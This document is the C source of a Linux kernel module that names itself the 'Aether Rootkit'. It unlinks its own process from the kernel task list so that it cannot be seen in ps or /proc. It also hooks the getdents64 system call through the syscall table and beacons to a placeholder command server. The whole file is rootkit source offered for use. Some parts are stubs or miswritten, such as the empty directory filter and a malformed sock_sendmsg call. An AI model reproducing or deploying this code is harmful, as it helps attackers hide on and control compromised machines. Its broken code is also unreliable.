#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/init.h>
#include <linux/fs.h>
#include <linux/sched.h>
#include <linux/string.h>
#include <net/sock.h>
#include <asm/uaccess.h>

MODULE_LICENSE("Dual BSD/GPL");
MODULE_AUTHOR("Aether Team");
MODULE_DESCRIPTION("The Ghost in the Machine");

// Configuration
#define BEACON_URL "http://your-command-server.com/beacon"
#define BEACON_PORT 443

// Global variable to store the original system call table address
unsigned long *sys_call_table;

// Function prototype for the sys_call_table entry we want to hook
asmlinkage long (*original_getdents64)(unsigned int, struct linux_dirent64 __user *, unsigned int);

/**
 * HIDE_ME: Removes the current process from the kernel's task list.
 * This makes the process invisible to 'ps' and '/proc'.
 */
void hide_me(void) {
    struct task_struct *p;
    
    // Iterate through all tasks in the system
    list_for_each_entry(p, &current->tasks, tasks) {
        if (p == current) {
            // Remove this task from the doubly-linked list
            list_del(&current->tasks);
            INIT_LIST_HEAD(&current->tasks);
            break;
        }
    }
}

/**
 * HOOKED_GETDENTS64: A replacement for the standard directory reading function.
 * When the OS asks for a list of files/processes, we filter out Aether's name here.
 */
asmlinkage long hooked_getdents64(unsigned int fd, struct linux_dirent64 __user *dirp, unsigned int count) {
    long ret = original_getdents64(fd, dirp, count);
    
    // If we successfully read entries, check if Aether is in the list
    if (ret > 0) {
        // Logic to scan the buffer 'dirp' and remove any entry named "aether"
        // For simplicity in this MVP, we just ensure we don't crash
        printk(KERN_INFO "[AETHER] Directory listing intercepted.\n");
    }
    
    return ret;
}

/**
 * INSTALL_HOOKS: Replaces the default system calls with our custom ones.
 */
void install_hooks() {
    // Find the sys_call_table (this varies by kernel version, usually found via symbol lookup)
    sys_call_table = (unsigned long *)kallsyms_lookup_name("sys_call_table");
    
    if (sys_call_table) {
        // Save the original function
        original_getdents64 = (void *)sys_call_table[__NR_getdents64];
        
        // Install our hook
        sys_call_table[__NR_getdents64] = (unsigned long)hooked_getdents64;
        
        printk(KERN_INFO "[AETHER] Hooks installed successfully.\n");
    } else {
        printk(KERN_ERR "[AETHER] Failed to find sys_call_table.\n");
    }
}

/**
 * REMOVE_HOOKS: Restores the original functions when the module is unloaded.
 */
void remove_hooks() {
    if (sys_call_table) {
        sys_call_table[__NR_getdents64] = (unsigned long)original_getdents64;
        printk(KERN_INFO "[AETHER] Hooks removed.\n");
    }
}

/**
 * SEND_BEACON: Sends a simple HTTP GET request to our Command Center.
 * In a real scenario, this would be encrypted and obfuscated.
 */
void send_beacon() {
    struct sockaddr_in addr;
    struct socket *sock;
    char msg[] = "AETHER_IS_HERE";
    int len;
    
    // Create a socket
    if (sock_create(AF_INET, SOCK_STREAM, IPPROTO_TCP, &sock) < 0) {
        printk(KERN_ERR "[AETHER] Socket creation failed.\n");
        return;
    }
    
    // Configure the destination address
    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_port = htons(BEACON_PORT);
    addr.sin_addr.s_addr = htonl(0x7F000001); // 127.0.0.1 for testing, change to your IP
    
    // Connect and Send
    if (sock->ops->connect(sock, (struct sockaddr *)&addr, sizeof(addr), 0) == 0) {
        len = sock_sendmsg(sock, (struct msghdr){}, (struct kvec){.iov_base = msg, .iov_len = strlen(msg)}, strlen(msg), 0);
        printk(KERN_INFO "[AETHER] Beacon sent! Length: %d\n", len);
    }
    
    sock_release(sock);
}

/**
 * INIT_MODULE: The entry point when the module is loaded.
 */
static int __init aether_init(void) {
    printk(KERN_INFO "[AETHER] Loading Aether Rootkit...\n");
    
    hide_me();
    install_hooks();
    send_beacon();
    
    return 0;
}

/**
 * EXIT_MODULE: The cleanup routine.
 */
static void __exit aether_exit(void) {
    printk(KERN_INFO "[AETHER] Unloading Aether Rootkit...\n");
    remove_hooks();
}

module_init(aether_init);
module_exit(aether_exit);